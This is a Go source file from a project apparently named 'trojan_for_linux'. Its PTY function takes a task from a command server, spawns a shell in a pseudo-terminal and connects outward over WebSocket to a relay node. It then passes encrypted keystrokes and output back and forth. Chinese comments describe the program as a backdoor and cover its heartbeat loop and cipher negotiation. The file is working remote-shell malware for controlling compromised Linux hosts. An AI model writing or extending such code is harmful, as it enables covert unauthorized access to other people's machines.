package core

import (
	"encoding/hex"
	"errors"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/creack/pty"
	"github.com/gorilla/websocket"
	"trojan_for_linux/tools"
)

// PTY 建立超级终端会话。
//
// 任务内容格式（master 拼装，格式契约见 openspec/specs/beacon-protocol）：
//
//	终端节点ws地址|16位会话密钥|可执行路径
//
// 与旧版实现的关键差异：不再回连自己的控制面下标，而是直连独立终端节点
// （pty_worker）的随机路由——终端通道与后门传输方式解耦，HTTP 轮询的后门
// 一样可以发起出站 WebSocket 连接。
//
// 会话密钥是 pty_worker 按会话铸发的一次性凭证（单次使用、短 TTL）；
// 节点接入密钥不会出现在任务内容里。
func PTY(newkey string, task_type string, task_time int64, task_content string) string {
	pty_addr := ""
	pty_key := ""
	exec_path := ""
	if task_content != "" {
		parts := strings.SplitN(task_content, "|", 3)
		if len(parts) == 3 && parts[0] != "" && parts[1] != "" && parts[2] != "" {
			pty_addr = parts[0]
			pty_key = parts[1]
			exec_path = parts[2]
		} else {
			TaskRetInfo(newkey, "参数错误", task_time)
			return ""
		}
	} else {
		TaskRetInfo(newkey, "参数为空", task_time)
		return ""
	}
	// 连接终端节点：type=t 表示后门侧，key 为按会话铸发的一次性凭证
	url := pty_addr + "?type=t&key=" + pty_key
	// 带上密文格式能力通告：终端节点据此选择回帧格式（未声明的一律旧格式）。
	ws, err_conn := dialDataPlane(url, cipherCapabilityHeader())
	if err_conn != nil {
		TaskRetInfo(newkey, "终端节点连接错误！"+err_conn.Error(), task_time)
		return ""
	}
	defer ws.Close()
	// 按 0xB3 第 2 段的长度选定帧密钥：32 个十六进制字符 = 会话密钥模式，
	// 16 个字符 = 存量共享密钥模式（部署级通讯密钥）。长度是 pty_worker
	// 铸发时的自描述，本端永远镜像服务端，不做试解。
	frameKey, keyErr := ptyFrameKey(pty_key)
	if keyErr != nil {
		TaskRetInfo(newkey, "会话密钥非法："+keyErr.Error(), task_time)
		return ""
	} //执行程序
	cmd := exec.Command(exec_path)
	cmd.SysProcAttr = &syscall.SysProcAttr{Setctty: true, Setsid: true}
	//句柄给到pty库做处理
	tty, err_pty := pty.Start(cmd)
	if err_pty != nil {
		TaskRetInfo(newkey, "启动终端错误！"+err_pty.Error(), task_time)
		return ""
	}
	// stop 结束会话：关闭 PTY 主端和 WS。关闭 PTY 主端既让阻塞中的 tty.Read
	// 立即返回，也向 shell 发送 SIGHUP——浏览器断开时必须主动走这一步，否则
	// shell 空闲时 tty.Read 会一直阻塞，后门无法回到心跳循环。
	var stopOnce sync.Once
	stop := func() {
		stopOnce.Do(func() {
			_ = ws.Close()
			_ = tty.Close()
		})
	}
	defer stop()

	// 窗口尺寸控制：pty_worker 用 WS Ping 载荷下发 vbpty1:resize:<cols>:<rows>。
	// 用 Ping 控制帧而不是数据帧，旧版终端节点不会发它，旧版后门收到也会按
	// RFC 自动回 Pong，不会把控制串写进 shell。所有 ping 都必须回 pong。
	ws.SetPingHandler(func(appData string) error {
		parts := strings.Split(appData, ":")
		if len(parts) == 4 && parts[0] == "vbpty1" && parts[1] == "resize" {
			cols, errC := strconv.ParseUint(parts[2], 10, 16)
			rows, errR := strconv.ParseUint(parts[3], 10, 16)
			if errC == nil && errR == nil && cols > 0 && rows > 0 {
				_ = pty.Setsize(tty, &pty.Winsize{Cols: uint16(cols), Rows: uint16(rows)})
			}
		}
		if err := ws.WriteControl(websocket.PongMessage, []byte(appData), time.Now().Add(10*time.Second)); err != nil && err != websocket.ErrCloseSent {
			return err
		}
		return nil
	})
	// 声明本后门支持窗口尺寸调整，终端节点收到后才会下发 resize 控制帧。
	_ = ws.WriteControl(websocket.PingMessage, []byte("vbpty1:hello:resize"), time.Now().Add(10*time.Second))

	// 密文格式协商状态（按会话存放，跨读写两个协程共享，内部加锁）。
	cs := tools.NewCipherState()

	// 能力声明帧：用会话密钥加密（本端与终端节点都持有它），声明本端
	// 支持的密文格式。走加密的首帧而不是明文请求头——请求头可以被
	// 链路上的攻击者剥掉，放在那里就等于没有声明。
	// 终端节点解不开就当旧格式数据帧处理（存量后门），向后兼容。
	if frameKey != "" {
		capFrame := tools.AESEncryptV3(tools.CipherCapabilityFrame(tools.CipherVersion3Int),
			frameKey, tools.CipherAAD(tools.CipherAADDirectionRequest, tools.CipherSubjectFromKey(frameKey)))
		_ = ws.WriteMessage(websocket.TextMessage, []byte(capFrame))
		// 声明帧已发出，本端随后的帧必须走 v3：pty_worker 收到合法的 v3
		// 声明帧后必然按 v3 回帧。只发声明不置位会让本端继续用旧格式，
		// 节点按 v3 解不开，终端会话刚配对就断。
		cs.SetDeclared(tools.CipherVersion3Int)
		cs.SetPeerV3(true)
	}

	//开启一个goroutin来获取 websocket 的消息
	go func() {
		for {
			_, message, err := ws.ReadMessage()
			if err != nil {
				stop()
				return
			}

			cs.Observe(string(message))
			// 解密判据必须区分「解密失败」与「解密成功但明文为空」：
			// AESDecrypt 对两者都返回空串，用空串判失败会把合法空明文
			// （终端的正常空输出）误判成密钥不匹配并杀掉子进程。
			msg_str, dec_ok := cs.DecryptAAD(string(message), frameKey,
				tools.CipherAAD(tools.CipherAADDirectionResponse, tools.CipherSubjectFromKey(frameKey)))
			if !dec_ok {
				// 解密失败（两侧密钥模式不一致）：不得把字节当作终端输入投递，
				// 直接结束会话，让浏览器/操作员看到连接关闭。
				stop()
				return
			} //将获取的对端输入内容写入到tty
			if _, err := tty.Write([]byte(msg_str)); err != nil {
				stop()
				return
			}
		}
	}()

	buf := make([]byte, 1024)
	TaskRetInfo(newkey, "连接成功", task_time)
	for {
		n, err := tty.Read(buf)
		if err != nil {
			break
		}
		pty_cry_data := cs.EncryptAAD(string(buf[:n]), frameKey,
			tools.CipherAAD(tools.CipherAADDirectionRequest, tools.CipherSubjectFromKey(frameKey)))
		if err := ws.WriteMessage(websocket.TextMessage, []byte(pty_cry_data)); err != nil {
			break
		}
	}
	stop()
	return ""
}

// ptySessionKeyLen 是终端会话密钥的字节长度（AES-128）。
//
// 与文件面的凭据握手无关：终端会话密钥由 pty_worker 按会话铸发，
// 0xB3 第 2 段恒为 32 个十六进制字符。
const ptySessionKeyLen = 16

// ptyFrameKey 解出 0xB3 第 2 段的终端帧密钥。
//
// 会话密钥由 pty_worker 按会话铸发，恒为 32 个十六进制字符（解码后 16 字节）。
// 本端不持任何部署级共享密钥，长度不符即视为参数错误。
func ptyFrameKey(sessionKey string) (string, error) {
	if len(sessionKey) != 2*ptySessionKeyLen {
		return "", errors.New("会话密钥长度非法（应为 32 个十六进制字符）")
	}
	raw, err := hex.DecodeString(sessionKey)
	if err != nil || len(raw) != ptySessionKeyLen {
		return "", errors.New("会话密钥不是合法的十六进制文本")
	}
	return string(raw), nil
}
